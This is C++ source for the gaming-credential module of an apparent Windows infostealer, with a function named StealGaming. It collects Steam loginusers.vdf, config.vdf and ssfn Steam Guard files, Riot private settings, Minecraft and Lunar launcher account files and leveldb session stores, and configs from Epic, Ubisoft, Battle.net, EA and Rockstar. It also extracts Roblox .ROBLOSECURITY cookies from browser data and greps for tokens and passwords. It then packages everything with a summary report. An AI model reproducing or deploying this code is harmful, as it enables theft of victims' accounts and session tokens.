#include "gaming.h"
#include "minijson.h"
#include "../utils/str.h"
#include <windows.h>
#include <filesystem>
#include <fstream>
#include <algorithm>
#include <cctype>
#include <cstring>
#include <set>

namespace fs = std::filesystem;

static const size_t kMaxFile = 8 * 1024 * 1024;
static const uint64_t kMaxTotal = 64 * 1024 * 1024;
static const size_t kScanMax = 256 * 1024;
static const int kMaxFiles = 128;
static const int kMaxSessions = 40;

static std::string GEnv(const wchar_t* name) {
    wchar_t b[32767];
    DWORD n = GetEnvironmentVariableW(name, b, 32767);
    if (!n || n >= 32767) return {};
    return WideToUtf8(std::wstring(b, n));
}
static std::string GLower(std::string s) {
    for (auto& c : s) c = (char)tolower((unsigned char)c);
    return s;
}
static std::string GClean(std::string s) {
    for (auto& c : s) {
        if (c == '\r' || c == '\n' || c == '\t') c = ' ';
        else if ((unsigned char)c < 0x20) c = ' ';
    }
    std::string o;
    bool sp = true;
    for (char c : s) {
        if (c == ' ') { if (!sp) o += c; sp = true; }
        else { o += c; sp = false; }
    }
    while (!o.empty() && o.front() == ' ') o.erase(o.begin());
    while (!o.empty() && o.back() == ' ') o.pop_back();
    return o;
}
static bool GHasFile(const std::string& p) {
    std::error_code ec;
    return fs::is_regular_file(p, ec);
}
static bool GIsDir(const std::string& p) {
    std::error_code ec;
    return fs::is_directory(p, ec);
}
static std::string SafeFn(std::string s) {
    for (auto& c : s) {
        bool ok = (c >= 'a' && c <= 'z') || (c >= 'A' && c <= 'Z') ||
                  (c >= '0' && c <= '9') || c == '-' || c == '_' || c == '.';
        if (!ok) c = '_';
    }
    if (s.empty()) s = "_";
    if (s.size() > 80) s.resize(80);
    return s;
}
static bool GRead(const std::string& p, std::vector<uint8_t>& out, size_t cap) {
    out.clear();
    std::ifstream f(p, std::ios::binary);
    if (!f) return false;
    std::string t((std::istreambuf_iterator<char>(f)), std::istreambuf_iterator<char>());
    if (t.empty()) return false;
    size_t n = t.size() > cap ? cap : t.size();
    out.assign(t.begin(), t.begin() + n);
    return true;
}
static bool IsText(const std::vector<uint8_t>& b) {
    size_t n = b.size() > 4096 ? 4096 : b.size();
    for (size_t i = 0; i < n; i++) if (b[i] == 0) return false;
    return true;
}

struct GCtx {
    GamingOut* o = nullptr;
    uint64_t total = 0;
    std::set<std::string> seen;
};
static void GAddFile(GCtx& c, const std::string& rel, std::vector<uint8_t>&& data,
                     long& counter) {
    if (data.empty()) return;
    if ((int)c.o->files.size() >= kMaxFiles) return;
    if (data.size() > kMaxFile) data.resize(kMaxFile);
    if (c.total + data.size() > kMaxTotal) return;
    if (c.seen.count(rel)) return;
    c.seen.insert(rel);
    GamingFile f;
    f.rel = rel;
    f.data = std::move(data);
    c.total += f.data.size();
    c.o->files.push_back(std::move(f));
    c.o->found = true;
    counter++;
}
static void GFile(GCtx& c, const std::string& full, const std::string& rel, long& counter) {
    if (full.empty() || !GHasFile(full)) return;
    std::vector<uint8_t> b;
    if (!GRead(full, b, kMaxFile) || b.empty()) return;
    GAddFile(c, rel, std::move(b), counter);
}
// barre un dir (no recursivo salvo flag) filtrando por extensiones; "" = todas
static void GDir(GCtx& c, const std::string& dir, const std::string& zipPre,
                 bool recursive, int maxFiles, const char** exts, int nexts, long& counter) {
    if (!GIsDir(dir)) return;
    std::error_code ec;
    int n = 0;
    auto take = [&](const fs::path& p) {
        if (n >= maxFiles || c.total >= kMaxTotal) return false;
        std::string fn;
        try { fn = p.filename().string(); } catch (...) { return true; }
        if (fn.empty() || fn[0] == '.') return true;
        if (nexts > 0) {
            std::string e;
            try { e = GLower(p.extension().string()); } catch (...) { e.clear(); }
            bool ok = false;
            for (int i = 0; i < nexts; i++) if (e == exts[i]) { ok = true; break; }
            if (!ok) return true;
        }
        std::error_code ec3;
        auto sz = fs::file_size(p, ec3);
        if (ec3 || sz == 0) return true;
        GFile(c, p.string(), zipPre + "/" + SafeFn(fn), counter);
        n++;
        return true;
    };
    if (recursive) {
        fs::recursive_directory_iterator it(dir, ec);
        if (ec) return;
        for (auto& e : it) {
            std::error_code ec2;
            bool reg = false;
            try { reg = e.is_regular_file(ec2); } catch (...) { reg = false; }
            if (!reg || ec2) continue;
            if (!take(e.path())) break;
        }
    } else {
        fs::directory_iterator it(dir, ec);
        if (ec) return;
        for (auto& e : it) {
            std::error_code ec2;
            if (!e.is_regular_file(ec2) || ec2) continue;
            if (!take(e.path())) break;
        }
    }
}
static void GAccount(GCtx& c, const std::string& a) {
    std::string t = GClean(a);
    if (t.empty() || t.size() > 64) return;
    auto& v = c.o->accounts;
    if (std::find(v.begin(), v.end(), t) == v.end() && v.size() < 24) v.push_back(t);
}
// lineas con sesion en texto (vdf/yaml/json/ini)
static void GScanSessions(GCtx& c, const std::string& tag, const std::vector<uint8_t>& b) {
    if ((int)c.o->sessions.size() / 80 >= kMaxSessions) return;
    if (!IsText(b) || b.empty()) return;
    size_t n = b.size() > kScanMax ? kScanMax : b.size();
    std::string s(b.begin(), b.begin() + n);
    std::string low = GLower(s);
    const char* kws[] = {"ssid", "session", "refresh_token", "access_token", "password", "remember"};
    size_t i = 0;
    int got = 0;
    while (i < s.size() && got < 6) {
        size_t j = s.find('\n', i);
        std::string ln = (j == std::string::npos) ? s.substr(i) : s.substr(i, j - i);
        i = (j == std::string::npos) ? s.size() : j + 1;
        std::string ll = GLower(ln);
        bool hit = false;
        for (auto k : kws) if (ll.find(k) != std::string::npos) { hit = true; break; }
        if (!hit) continue;
        ln = GClean(ln);
        if (ln.size() > 220) ln.resize(220);
        // evita volcar blobs gigantes: corta valores >120 chars
        c.o->sessions += "[" + tag + "] " + ln + "\n";
        got++;
    }
}

// ---- Lunar Client moderno (launcher Electron, sin accounts.json) ----
static bool HasKw(const std::string& low) {
    return low.find("token") != std::string::npos ||
           low.find("session") != std::string::npos ||
           low.find("xbox") != std::string::npos ||
           low.find("microsoft") != std::string::npos ||
           low.find("minecraft") != std::string::npos ||
           low.find("auth") != std::string::npos ||
           low.find("refresh") != std::string::npos ||
           low.find("login") != std::string::npos ||
           low.find("account") != std::string::npos;
}
// concatena .ldb/.log de un leveldb; solo guarda si hay keywords de sesion
static void LunarDb(GCtx& c, const std::string& dir, const std::string& zipName,
                    long& counter, int maxF) {
    if (!GIsDir(dir)) return;
    std::vector<uint8_t> head;
    {
        std::error_code ec;
        fs::directory_iterator it(dir, ec);
        if (ec) return;
        int n = 0;
        for (auto& e : it) {
            if (n >= maxF || head.size() >= kScanMax) break;
            std::error_code ec2;
            if (!e.is_regular_file(ec2) || ec2) continue;
            std::string ext;
            try { ext = GLower(e.path().extension().string()); } catch (...) { ext.clear(); }
            if (ext != ".ldb" && ext != ".log") continue;
            std::vector<uint8_t> b;
            if (!GRead(e.path().string(), b, kScanMax) || b.empty()) continue;
            if (head.size() + b.size() > kScanMax) break;
            head.insert(head.end(), b.begin(), b.end());
            n++;
        }
    }
    if (head.empty()) return;
    std::string s(head.begin(), head.end());
    if (!HasKw(GLower(s))) return;
    std::vector<uint8_t> cat;
    {
        std::error_code ec;
        fs::directory_iterator it(dir, ec);
        if (!ec) for (auto& e : it) {
            if (cat.size() >= kMaxFile || c.total >= kMaxTotal) break;
            std::error_code ec2;
            if (!e.is_regular_file(ec2) || ec2) continue;
            std::string ext;
            try { ext = GLower(e.path().extension().string()); } catch (...) { ext.clear(); }
            if (ext != ".ldb" && ext != ".log") continue;
            std::vector<uint8_t> b;
            if (!GRead(e.path().string(), b, kMaxFile) || b.empty()) continue;
            if (cat.size() + b.size() > kMaxFile) break;
            cat.insert(cat.end(), b.begin(), b.end());
        }
    }
    if (cat.empty()) return;
    GAddFile(c, zipName, std::move(cat), counter);
    GScanSessions(c, "lunar", head);
}
static void LunarAccounts(GCtx& c, const std::string& jsFile) {
    std::ifstream f(jsFile, std::ios::binary);
    if (!f) return;
    std::string s((std::istreambuf_iterator<char>(f)), std::istreambuf_iterator<char>());
    if (s.empty()) return;
    if (s.size() > 65536) s.resize(65536);
    J root;
    if (!JParse(s, root) || root.t != 6) return;
    const char* keys[] = {"selectedAccount", "username", "name", "uuid", "id", "account"};
    for (auto k : keys) {
        const J* v = JGet(root, k);
        if (v && v->t == 4 && !v->s.empty() && v->s.size() < 64) {
            GAccount(c, "MC:" + v->s);
            return;
        }
    }
    const J* mp = JGet(root, "minecraftProfile");
    if (mp && mp->t == 6) {
        const J* nm = JGet(*mp, "name");
        if (nm && nm->t == 4 && !nm->s.empty()) GAccount(c, "MC:" + nm->s);
    }
}

static std::string SteamRoot() {
    // 1) registro Valve\Steam\SteamPath
    HKEY h = nullptr;
    if (RegOpenKeyExW(HKEY_CURRENT_USER, L"Software\\Valve\\Steam", 0, KEY_READ, &h)
        == ERROR_SUCCESS) {
        wchar_t b[1024];
        DWORD cb = sizeof(b), t = 0;
        if (RegQueryValueExW(h, L"SteamPath", nullptr, &t, (LPBYTE)b, &cb) == ERROR_SUCCESS
            && (t == REG_SZ || t == REG_EXPAND_SZ) && cb >= 2) {
            std::string p = WideToUtf8(std::wstring(b, cb / 2));
            while (!p.empty() && p.back() == 0) p.pop_back();
            for (auto& ch : p) if (ch == '/') ch = '\\';
            RegCloseKey(h);
            if (GIsDir(p)) return p;
        } else {
            RegCloseKey(h);
        }
    }
    // 2) defaults
    std::string pf86 = GEnv(L"ProgramFiles(x86)");
    std::string pf64 = GEnv(L"ProgramFiles");
    const std::string c1 = pf86.empty() ? "" : pf86 + "\\Steam";
    const std::string c2 = pf64.empty() ? "" : pf64 + "\\Steam";
    if (!c1.empty() && GIsDir(c1)) return c1;
    if (!c2.empty() && GIsDir(c2) && c2 != c1) return c2;
    return {};
}

static void SteamUsers(const std::string& vdf, GCtx& c) {
    // "AccountName"\t\t"nombre" (hasta 8)
    std::ifstream f(vdf, std::ios::binary);
    if (!f) return;
    std::string s((std::istreambuf_iterator<char>(f)), std::istreambuf_iterator<char>());
    if (s.size() > 1024 * 1024) s.resize(1024 * 1024);
    size_t p = 0;
    int n = 0;
    while (n < 8 && (p = GLower(s).find("accountname", p)) != std::string::npos) {
        size_t q1 = s.find('"', p + 11);
        if (q1 == std::string::npos) break;
        size_t q2 = s.find('"', q1 + 1);
        if (q2 == std::string::npos || q2 - q1 > 72) { p = q1 + 1; continue; }
        GAccount(c, s.substr(q1 + 1, q2 - q1 - 1));
        p = q2 + 1;
        n++;
    }
}

GamingOut StealGaming(const BrowserOut* brow) {
    GamingOut o;
    GCtx c;
    c.o = &o;
    try {
        std::string appdata = GEnv(L"APPDATA");
        std::string local = GEnv(L"LOCALAPPDATA");
        std::string home = GEnv(L"USERPROFILE");
        static const char* kTxt[] = {".json",".ini",".yaml",".yml",".txt",".vdf",".config",".dat"};

        // ---- Steam ----
        {
            std::string st = SteamRoot();
            if (!st.empty()) {
                std::string lu = st + "\\config\\loginusers.vdf";
                GFile(c, lu, "Gaming/Steam/loginusers.vdf", o.nsteam);
                if (GHasFile(lu)) {
                    SteamUsers(lu, c);
                    std::vector<uint8_t> b;
                    if (GRead(lu, b, kScanMax) && IsText(b))
                        GScanSessions(c, "steam", b);
                }
                GFile(c, st + "\\config\\config.vdf", "Gaming/Steam/config.vdf", o.nsteam);
                // ssfn* (Steam Guard machine auth)
                std::error_code ec;
                fs::directory_iterator it(st, ec);
                int n = 0;
                if (!ec) for (auto& e : it) {
                    if (n >= 8 || c.total >= kMaxTotal) break;
                    std::error_code ec2;
                    if (!e.is_regular_file(ec2) || ec2) continue;
                    std::string fn;
                    try { fn = e.path().filename().string(); } catch (...) { continue; }
                    std::string fl = GLower(fn);
                    if (fl.rfind("ssfn", 0) != 0) continue;
                    GFile(c, e.path().string(), "Gaming/Steam/" + SafeFn(fn), o.nsteam);
                    n++;
                }
            }
        }
        // ---- Epic ----
        if (!local.empty()) {
            std::string sv = local + "\\EpicGamesLauncher\\Saved";
            if (GIsDir(sv)) {
                GDir(c, sv, "Gaming/Epic", false, 8, kTxt, 8, o.nepic);
                GDir(c, sv + "\\Config\\Windows", "Gaming/Epic/Config", false, 8,
                     kTxt, 8, o.nepic);
            }
        }
        // ---- Riot ----
        if (!local.empty()) {
            std::string rc = local + "\\Riot Games\\Riot Client";
            if (GIsDir(rc)) {
                GFile(c, rc + "\\Data\\RiotGamesPrivateSettings.yaml",
                      "Gaming/Riot/RiotGamesPrivateSettings.yaml", o.nriot);
                GFile(c, rc + "\\Config\\RiotClientSettings.yaml",
                      "Gaming/Riot/RiotClientSettings.yaml", o.nriot);
                GFile(c, rc + "\\Config\\RiotClientPrivateSettings.yaml",
                      "Gaming/Riot/RiotClientPrivateSettings.yaml", o.nriot);
                GFile(c, rc + "\\lockfile", "Gaming/Riot/lockfile", o.nriot);
                GFile(c, rc + "\\Config\\lockfile", "Gaming/Riot/lockfile", o.nriot);
                GDir(c, rc + "\\Data", "Gaming/Riot/Data", false, 8, kTxt, 8, o.nriot);
                for (auto& f : o.files) {
                    if (f.rel.rfind("Gaming/Riot/", 0) == 0)
                        GScanSessions(c, "riot", f.data);
                }
            }
        }
        // ---- Minecraft vanilla + TLauncher ----
        if (!appdata.empty()) {
            std::string mc = appdata + "\\.minecraft";
            const char* fns[] = {"launcher_accounts.json", "launcher_profiles.json",
                                 "TlauncherProfiles.json", "servers.dat", "servers.dat_old",
                                 "usercache.json"};
            for (auto fn : fns)
                GFile(c, mc + "\\" + fn, std::string("Gaming/Minecraft/") + fn, o.nmc);
            // nombres de perfiles MSA para el preview
            std::string la = mc + "\\launcher_accounts.json";
            if (GHasFile(la)) {
                std::ifstream f(la, std::ios::binary);
                if (f) {
                    std::string s((std::istreambuf_iterator<char>(f)),
                                  std::istreambuf_iterator<char>());
                    if (s.size() > 2 * 1024 * 1024) s.resize(2 * 1024 * 1024);
                    J root;
                    if (JParse(s, root)) {
                        const J* acc = JGet(root, "accounts");
                        if (acc && acc->t == 6) {
                            for (auto& kv : acc->o) {
                                if (kv.second.t != 6) continue;
                                const J* mc2 = JGet(kv.second, "minecraftProfile");
                                if (mc2 && mc2->t == 6) {
                                    const J* nm = JGet(*mc2, "name");
                                    if (nm && nm->t == 4) GAccount(c, "MC:" + nm->s);
                                } else {
                                    const J* un = JGet(kv.second, "username");
                                    if (un && un->t == 4) GAccount(c, "MC:" + un->s);
                                }
                                if (o.accounts.size() >= 12) break;
                            }
                        }
                    }
                    if (IsText(std::vector<uint8_t>(s.begin(), s.end())))
                        GScanSessions(c, "minecraft",
                                      std::vector<uint8_t>(s.begin(), s.end()));
                }
            }
            // launchers alternativos
            GFile(c, appdata + "\\PrismLauncher\\accounts.json",
                  "Gaming/Minecraft/Prism_accounts.json", o.nmc);
            GFile(c, appdata + "\\PolyMC\\accounts.json",
                  "Gaming/Minecraft/PolyMC_accounts.json", o.nmc);
            GFile(c, appdata + "\\MultiMC\\accounts.json",
                  "Gaming/Minecraft/MultiMC_accounts.json", o.nmc);
            GDir(c, appdata + "\\feather", "Gaming/Minecraft/Feather", false, 6,
                 kTxt, 8, o.nmc);
            GDir(c, appdata + "\\.feather", "Gaming/Minecraft/Feather", false, 6,
                 kTxt, 8, o.nmc);
            GDir(c, appdata + "\\Badlion Client", "Gaming/Minecraft/Badlion", false, 6,
                 kTxt, 8, o.nmc);
            GDir(c, appdata + "\\.essential", "Gaming/Minecraft/Essential", false, 6,
                 kTxt, 8, o.nmc);
        }
        // Lunar Client moderno: sin accounts.json; sesion en launcher Electron
        // (%APPDATA%\lunarclient) + settings (%USERPROFILE%\.lunarclient)
        if (!home.empty()) {
            std::string lhome = home + "\\.lunarclient";
            GFile(c, lhome + "\\accounts_state.json",
                  "Gaming/Minecraft/Lunar/accounts_state.json", o.nmc);
            GDir(c, lhome + "\\settings", "Gaming/Minecraft/Lunar/settings",
                 false, 8, kTxt, 8, o.nmc);
            const char* jfs[] = {"accounts_state.json", "settings\\launcher.json",
                                 "settings\\cache.json"};
            for (auto jf : jfs) LunarAccounts(c, lhome + "\\" + jf);
        }
        if (!appdata.empty()) {
            std::string lc = appdata + "\\lunarclient";
            if (GIsDir(lc)) {
                GFile(c, lc + "\\Preferences",
                      "Gaming/Minecraft/Lunar/Preferences", o.nmc);
                GFile(c, lc + "\\Network\\Cookies",
                      "Gaming/Minecraft/Lunar/Cookies", o.nmc);
                LunarDb(c, lc + "\\Local Storage\\leveldb",
                        "Gaming/Minecraft/Lunar/localstorage.ldb", o.nmc, 24);
                LunarDb(c, lc + "\\Session Storage",
                        "Gaming/Minecraft/Lunar/sessionstorage.ldb", o.nmc, 12);
                std::error_code lec;
                fs::directory_iterator lit(lc + "\\IndexedDB", lec);
                int nd = 0;
                if (!lec) for (auto& e : lit) {
                    if (nd >= 10 || c.total >= kMaxTotal) break;
                    std::error_code ec2;
                    if (!e.is_directory(ec2) || ec2) continue;
                    std::string dn;
                    try { dn = e.path().filename().string(); } catch (...) { continue; }
                    LunarDb(c, e.path().string(),
                            "Gaming/Minecraft/Lunar/idb_" + SafeFn(dn) + ".ldb",
                            o.nmc, 12);
                    nd++;
                }
            }
        }
        // ---- Ubisoft / GOG / Battle.net / EA / Rockstar (best effort) ----
        if (!local.empty()) {
            std::string ub = local + "\\Ubisoft Game Launcher";
            GFile(c, ub + "\\settings.yml", "Gaming/Ubisoft/settings.yml", o.nother);
            GFile(c, ub + "\\users.dat", "Gaming/Ubisoft/users.dat", o.nother);
            GDir(c, ub, "Gaming/Ubisoft", false, 8, kTxt, 8, o.nother);
        }
        if (!appdata.empty()) {
            GDir(c, appdata + "\\GOG.com\\Galaxy", "Gaming/GOG", false, 8,
                 kTxt, 8, o.nother);
            GFile(c, appdata + "\\Battle.net\\Battle.net.config",
                  "Gaming/BattleNet/Battle.net.config", o.nother);
            GDir(c, appdata + "\\Battle.net\\Account", "Gaming/BattleNet/Account",
                 false, 8, kTxt, 8, o.nother);
        }
        if (!local.empty()) {
            GDir(c, local + "\\Electronic Arts\\EA Desktop", "Gaming/EA", false, 8,
                 kTxt, 8, o.nother);
        }
        if (!home.empty()) {
            GDir(c, home + "\\Documents\\Rockstar Games\\Social Club",
                 "Gaming/Rockstar", false, 8, kTxt, 8, o.nother);
        }
        // ---- Roblox: .ROBLOSECURITY desde cookies de browsers ----
        if (brow) {
            for (auto& b : brow->items) {
                const std::string& ck = b.cookies;
                size_t i = 0;
                while (i < ck.size()) {
                    size_t j = ck.find('\n', i);
                    std::string ln = (j == std::string::npos) ? ck.substr(i)
                                                              : ck.substr(i, j - i);
                    i = (j == std::string::npos) ? ck.size() : j + 1;
                    if (ln.find("ROBLOSECURITY") == std::string::npos) continue;
                    // Netscape: host TAB ... TAB name TAB value
                    std::vector<std::string> flds;
                    size_t a = 0;
                    while (a <= ln.size()) {
                        size_t t = ln.find('\t', a);
                        if (t == std::string::npos) { flds.push_back(ln.substr(a)); break; }
                        flds.push_back(ln.substr(a, t - a));
                        a = t + 1;
                    }
                    if (flds.size() < 7) continue;
                    std::string nm = flds[flds.size() - 2];
                    std::string val = flds[flds.size() - 1];
                    if (nm.find("ROBLOSECURITY") == std::string::npos) continue;
                    if (val.size() < 100) continue;
                    std::string tag = b.name + " [roblox]";
                    o.roblox += "[" + tag + "] " + nm + "=" + val + "\n";
                    o.nroblox++;
                    GAccount(c, "Roblox@" + b.name);
                    if (o.nroblox >= 8) break;
                }
                if (o.nroblox >= 8) break;
            }
            if (o.nroblox > 0) o.found = true;
        }
    } catch (...) {}

    o.nfiles = (long)o.files.size();
    std::string r = "\xF0\x9F\x8E\xAE Gaming \xF0\x9F\x8E\xAE\n";
    r += "  \xE2\x80\xA2 gaming=steam=" + std::to_string(o.nsteam) +
         " epic=" + std::to_string(o.nepic) + " riot=" + std::to_string(o.nriot) +
         " mc=" + std::to_string(o.nmc) + " roblox=" + std::to_string(o.nroblox) +
         " other=" + std::to_string(o.nother) + " files=" + std::to_string(o.nfiles) + "\n";
    if (!o.found && o.files.empty() && o.nroblox == 0) {
        r += "  \xE2\x80\xA2 No gaming artefacts found";
    } else {
        size_t n = o.accounts.size() > 10 ? 10 : o.accounts.size();
        for (size_t i = 0; i < n; i++) r += "  \xE2\x80\xA2 " + o.accounts[i] + "\n";
        if (o.accounts.size() > n)
            r += "  \xE2\x80\xA2 ...+" + std::to_string(o.accounts.size() - n) + " more";
    }
    o.summary = r;
    return o;
}
std::string BuildGamingMsg(const GamingOut& g) { return g.summary; }
